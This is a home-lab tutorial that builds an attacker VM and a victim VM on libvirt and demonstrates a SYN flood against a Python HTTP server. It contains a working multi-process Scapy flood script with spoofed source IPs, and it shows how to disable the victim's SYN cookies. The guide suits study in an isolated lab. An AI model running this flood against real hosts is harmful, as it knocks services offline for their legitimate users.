# SYN Flood Lab

Two Ubuntu 24.04 VMs on libvirt's default NAT network — one attacker, one victim. This doc walks from zero to a working SYN flood demo.

## Layout

```
/mnt/Data/syn_flood/
├── images/noble-server-cloudimg-amd64.img   # base cloud image (untouched)
└── cloud-init/
    ├── network-config
    ├── victim-user-data
    └── attacker-user-data
/var/lib/libvirt/images/                      # VM disks and seed ISOs
```

VM disks live in `/var/lib/libvirt/images/` because libvirt's QEMU user is often blocked by AppArmor from reading disks elsewhere.

---

## 1. Initial setup

### 1.1 Get the base image

```bash
mkdir -p /mnt/Data/syn_flood/images
cd /mnt/Data/syn_flood/images
wget https://cloud-images.ubuntu.com/noble/current/noble-server-cloudimg-amd64.img
```

### 1.2 Copy and resize disks

Copy the base image once per VM, then grow each copy. qcow2 only uses space as it's written, so 10G is a ceiling, not a commitment.

```bash
sudo cp /mnt/Data/syn_flood/images/noble-server-cloudimg-amd64.img \
        /var/lib/libvirt/images/syn-victim.qcow2
sudo cp /mnt/Data/syn_flood/images/noble-server-cloudimg-amd64.img \
        /var/lib/libvirt/images/syn-attacker.qcow2
sudo qemu-img resize /var/lib/libvirt/images/syn-victim.qcow2 10G
sudo qemu-img resize /var/lib/libvirt/images/syn-attacker.qcow2 10G
```

Check: `sudo qemu-img info /var/lib/libvirt/images/syn-victim.qcow2` → `file format: qcow2`, `corrupt: false`.

### 1.3 Write cloud-init files

```bash
mkdir -p /mnt/Data/syn_flood/cloud-init
```

**`network-config`** — shared by both VMs. Matches any `en*` interface **by name, not MAC**. Pinning to a MAC breaks DHCP when libvirt picks a different one.

```yaml
network:
  version: 2
  ethernets:
    anyether:
      match:
        name: "en*"
      dhcp4: true
```

**`victim-user-data`**:

```yaml
#cloud-config
hostname: syn-victim
ssh_pwauth: true
users:
  - name: victim
    shell: /bin/bash
    sudo: ALL=(ALL) NOPASSWD:ALL
    lock_passwd: false
    plain_text_passwd: victim
```

**`attacker-user-data`**: same, with `hostname: syn-attacker` and user/password `attacker`.

> `#cloud-config` on line 1 is required. These are throwaway lab credentials — do not reuse real passwords.

### 1.4 Build seed ISOs

`cloud-localds` packs network-config + user-data into a small disk labelled `cidata` that cloud-init reads on first boot.

```bash
sudo cloud-localds --network-config=/mnt/Data/syn_flood/cloud-init/network-config \
     /var/lib/libvirt/images/syn-victim-seed.iso \
     /mnt/Data/syn_flood/cloud-init/victim-user-data

sudo cloud-localds --network-config=/mnt/Data/syn_flood/cloud-init/network-config \
     /var/lib/libvirt/images/syn-attacker-seed.iso \
     /mnt/Data/syn_flood/cloud-init/attacker-user-data
```

---

## 2. Create the VMs

Confirm the `default` network is active: `sudo virsh net-list --all`

```bash
sudo virt-install --name syn-victim --memory 2048 --vcpus 1 \
     --disk path=/var/lib/libvirt/images/syn-victim.qcow2,format=qcow2 \
     --disk path=/var/lib/libvirt/images/syn-victim-seed.iso,device=cdrom \
     --network network=default --osinfo ubuntu24.04 \
     --import --graphics none --noautoconsole

sudo virt-install --name syn-attacker --memory 2048 --vcpus 1 \
     --disk path=/var/lib/libvirt/images/syn-attacker.qcow2,format=qcow2 \
     --disk path=/var/lib/libvirt/images/syn-attacker-seed.iso,device=cdrom \
     --network network=default --osinfo ubuntu24.04 \
     --import --graphics none --noautoconsole
```

| Option | Meaning |
|---|---|
| `--import` | Boot the existing disk, skip the installer |
| `--disk ...,device=cdrom` | Attach the seed as a virtual CD for cloud-init |
| `--network network=default` | Join the NAT network; libvirt picks the MAC |
| `--osinfo ubuntu24.04` | Pick sensible virtual hardware |
| `--graphics none --noautoconsole` | No window; return to the prompt immediately |

`virt-install` creates and **starts** the VM.

---

## 3. Start the VMs

```bash
sudo virsh start syn-victim
sudo virsh start syn-attacker
```

Check state: `sudo virsh list --all`

Other useful commands:

```bash
sudo virsh shutdown syn-victim   # clean power off
sudo virsh destroy  syn-victim   # hard power off (if shutdown hangs)
sudo virsh console  syn-victim   # serial console — use if SSH fails
```

---

## 4. SSH login

Wait ~1 minute after boot, then get the IPs:

```bash
sudo virsh net-dhcp-leases default
sudo virsh domiflist syn-victim     # match a lease to a VM by MAC
```

In this setup: attacker `192.168.122.39`, victim `192.168.122.152` (yours may differ).

```bash
ssh attacker@192.168.122.39     # password: attacker
ssh victim@192.168.122.152      # password: victim
```

Verify they can reach each other:

```bash
# on attacker
ping -c 4 192.168.122.152
```

Four replies = good.

---

## 5. Start the server on the victim

```bash
# on victim
cd ~
python3 -m http.server 8000 --bind 0.0.0.0
```

From the host, confirm it's reachable:

```bash
curl http://192.168.122.152:8000/
```

You should see the Python server's "Serving HTTP on 0.0.0.0 port 8000…" message and a 200 response to curl.

---

## 6. The attacker

### 6.1 Install Scapy

On the attacker VM:

```bash
sudo apt update
sudo apt install -y python3-scapy
```

Verify: `python3 -c "import scapy; print(scapy.__version__)"`

### 6.2 Send one packet first

Before flooding, confirm a single SYN reaches the victim. Save as `one_packet.py`:

```python
from scapy.all import IP, TCP, send

pkt = IP(dst="192.168.122.152") / TCP(dport=8000, flags="S")
send(pkt)
print("sent")
```

Run with `sudo` (raw sockets need root).

### 6.3 The flood script

`syn_flood.py` — multi-process, batch-sent, spoofed source IPs:

```python
import multiprocessing as mp
import time
from scapy.all import conf
conf.verb = 0

TARGET  = "192.168.122.152"
PORT    = 8000
BATCH   = 1000
WORKERS = 4


def flood(target, port, batch):
    from scapy.all import IP, TCP, send, RandIP, RandShort, conf
    conf.verb = 0
    while True:
        pkts = [
            IP(dst=target, src=RandIP()) / TCP(
                sport=RandShort(), dport=port, flags="S")
            for _ in range(batch)
        ]
        send(pkts)


if __name__ == "__main__":
    procs = [
        mp.Process(target=flood, args=(TARGET, PORT, BATCH))
        for _ in range(WORKERS)
    ]
    for p in procs:
        p.start()

    start = time.time()
    try:
        while True:
            time.sleep(1)
            print(f"[+] running {len(procs)} workers, {time.time()-start:.0f}s")
    except KeyboardInterrupt:
        print("\n[!] stopping")
        for p in procs:
            p.terminate()
        for p in procs:
            p.join()
```

Run: `sudo python3 syn_flood.py` — Ctrl-C to stop.

---

## 7. Watch the effect

### On the victim — shrink the limits so the effect is visible

Linux defends against SYN floods by default. To *see* the effect, weaken the victim:

```bash
# on victim
sudo sysctl -w net.ipv4.tcp_max_syn_backlog=32
sudo sysctl -w net.ipv4.tcp_syncookies=0
```

- `tcp_max_syn_backlog` — ceiling for the half-open queue
- `tcp_syncookies=0` — disables SYN cookies, so a full queue actually drops SYNs

### Monitor

**On the victim — SYN_RECV count:**
```bash
watch -n1 "ss -tan state syn-recv | grep -c ':8000'"
```

The count climbs to the victim's actual limit and stays there. **Note:** Python's `http.server` calls `listen(5)`, and the kernel queues `backlog + 1`, so you'll see it cap at **6**, not 32. The sysctl is a ceiling — the socket's own backlog is the real limit.

**On the victim — dropped SYNs:**
```bash
watch -n1 "netstat -s | grep -i 'SYNs to LISTEN'"
```

The "dropped" counter rises during the flood.

**On the victim — tcpdump:**
```bash
sudo tcpdump -i enp1s0 -n tcp port 8000
```

You see SYNs from many different source IPs. Because sources are spoofed, the victim replies SYN-ACK to fake IPs and **no RST comes back** — that's what makes it a real SYN flood (with a real source IP, the attacker's kernel sends RST, which cleans up the half-open entry).

**From the host — curl during flood:**
```bash
# while syn_flood.py is running
curl --max-time 2 http://192.168.122.152:8000/
```

Should time out.

**From the host — normal traffic baseline:**

Your `hit_victim.py` (sends N HTTP requests on fresh connections, logs to CSV) gives a before/during/after comparison: success rate and latency collapse while the flood runs and recover after.

---

## 8. Final comments & pitfalls

### What the attack actually does

A SYN flood fills the victim's half-open connection queue. Each SYN creates an entry that lives in `SYN_RECV` until the handshake completes or times out. With a spoofed source, the handshake never completes — no RST comes back — so entries pile up until the queue is full and new legitimate connections get dropped.

The attack targets a **specific service on a specific port**, not the whole machine. If no server is listening on :8000, the victim's kernel replies with RST and nothing queues — the flood has no effect.

### Pitfalls

- **`network-config` pinning by MAC breaks DHCP.** Match by name (`en*`) instead.
- **Sysctl isn't the real limit.** `tcp_max_syn_backlog` is a ceiling; the socket's `listen()` backlog is the actual queue size (`min(listen_backlog, tcp_max_syn_backlog)`). Python `http.server` uses `listen(5)` → effective SYN queue of 6. To see a bigger queue, start the server with a larger backlog.
- **SYN cookies on by default.** With `tcp_syncookies=1`, the kernel answers SYNs statelessly even when the queue is full — the victim stays reachable. Set to 0 to show the effect clearly.
- **Spoofing needs root.** Raw sockets require `sudo` on the attacker.
- **Single-threaded Python `http.server` amplifies the effect.** It handles one request at a time, so a small flood freezes it. A threaded server or nginx would need more load to show the same thing.
- **Reboot resets sysctls.** All changes made with `sysctl -w` are temporary. Re-apply after a reboot.
- **Seed ISOs and user-data contain plaintext passwords.** Keep them out of a public repo or add to `.gitignore`.

### Why the VM disks live in `/var/lib/libvirt/images/`

Libvirt's QEMU user is often blocked by AppArmor from reading disks stored elsewhere (e.g. `/mnt/Data`). Put disks in `/var/lib/libvirt/images/` and libvirt handles ownership itself. If a VM fails with "permission denied", that's the likely cause.